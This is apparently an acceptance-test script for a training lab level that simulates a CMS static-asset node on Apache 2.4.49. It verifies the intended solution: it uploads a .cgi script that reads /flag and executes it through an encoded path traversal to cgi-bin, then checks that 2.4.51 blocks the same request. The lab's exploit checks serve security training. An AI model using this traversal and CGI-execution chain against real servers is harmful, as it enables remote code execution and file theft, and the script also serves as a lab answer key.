#!/usr/bin/env bash
# 第 15 关验收：正常业务 / 预期解（Apache 2.4.49 路径穿越执行 CGI）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8095
export LAB_FIXED_PORT=$((PORT + 10000))
FIXED="http://127.0.0.1:${LAB_FIXED_PORT}"

echo "== 第 15 关 · Folio CMS 静态资源 =="
lab_down; lab_up; lab_wait /healthz.php

printf '\n[1] 正常业务\n'
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "asset=@$HERE/src/seed/site.css;filename=site.css" "$BASE/upload.php" || true)
assert_contains "$redir" "saved=site.css" "合法样式表同步成功并回到资源列表"
page=$(curl -sS "$BASE/index.php")
assert_contains "$page" "site.css" "资源清单出现新文件"
css=$(curl -sS "$BASE/assets/site.css")
assert_contains "$css" ".hero" "静态节点可直接返回资源内容"
assert_contains "$(curl -sS "$BASE/cgi-bin/env.cgi")" "Folio static node" "节点环境检查脚本可运行"

printf '\n[2] 反例\n'
printf '<?php echo "probe"; ?>\n' > "$TMP/blocked.php"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "asset=@$TMP/blocked.php;filename=blocked.php" "$BASE/upload.php" || true)
assert_contains "$redir" "error=type" "脚本扩展名被资源类型校验拒绝"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/assets/blocked.php")" "404" "被拒绝的文件没有同步到静态节点"
assert_not_contains "$(curl -sS "$BASE/index.php")" "blocked.php" "资源清单没有出现被拒绝的文件"

printf '\n[3] 预期解（编码路径穿越 + CGI 执行上传文件）\n'
cat > "$TMP/probe.cgi" <<'CGI'
#!/bin/sh
printf 'Content-Type: text/plain\r\n\r\n'
cat /flag
CGI
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "asset=@$TMP/probe.cgi;filename=probe.cgi" "$BASE/upload.php" || true)
assert_contains "$redir" "saved=probe.cgi" "诊断工具以 .cgi 资源同步成功"
direct=$(curl -sS "$BASE/assets/probe.cgi" || true)
assert_contains "$direct" "#!/bin/sh" "直接访问静态路径只返回源文件"
assert_not_contains "$direct" "$FLAG" "直接访问静态路径不执行脚本"
out=$(curl -sS --path-as-is "$BASE/cgi-bin/.%2e/static/probe.cgi" || true)
assert_contains "$out" "$FLAG" "编码穿越进入 CGI 目录后执行上传文件并读到 flag"
plain=$(curl -sS --path-as-is "$BASE/cgi-bin/../static/probe.cgi" || true)
assert_not_contains "$plain" "$FLAG" "未编码的路径穿越不产生执行"

printf '\n[4] 修复版本对照\n'
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$FIXED/cgi-bin/env.cgi")" "200" "2.4.51 节点自身可用"
fixed=$(curl -sS --path-as-is "$FIXED/cgi-bin/.%2e/static/probe.cgi" || true)
assert_not_contains "$fixed" "$FLAG" "2.4.51 拒绝同一编码穿越请求"
fixed_direct=$(curl -sS "$FIXED/assets/probe.cgi" || true)
assert_not_contains "$fixed_direct" "$FLAG" "2.4.51 直接静态访问同样不执行"

printf '\n[5] 无剧透\n'
lab_spoiler / /index.php /cgi-bin/env.cgi /_folio/assets/admin.js

printf '\n[6] 重置\n'
lab_reset; lab_wait /healthz.php
assert_contains "$(curl -sS "$BASE/index.php")" "静态节点还没有资源" "重置后资源清单归零"
cat > "$TMP/again.cgi" <<'CGI'
#!/bin/sh
printf 'Content-Type: text/plain\r\n\r\n'
cat /flag
CGI
curl -sS -o /dev/null -F "asset=@$TMP/again.cgi;filename=again.cgi" "$BASE/upload.php" || true
out=$(curl -sS --path-as-is "$BASE/cgi-bin/.%2e/static/again.cgi" || true)
assert_contains "$out" "$FLAG" "重置后同一链路仍然成立"

lab_finish
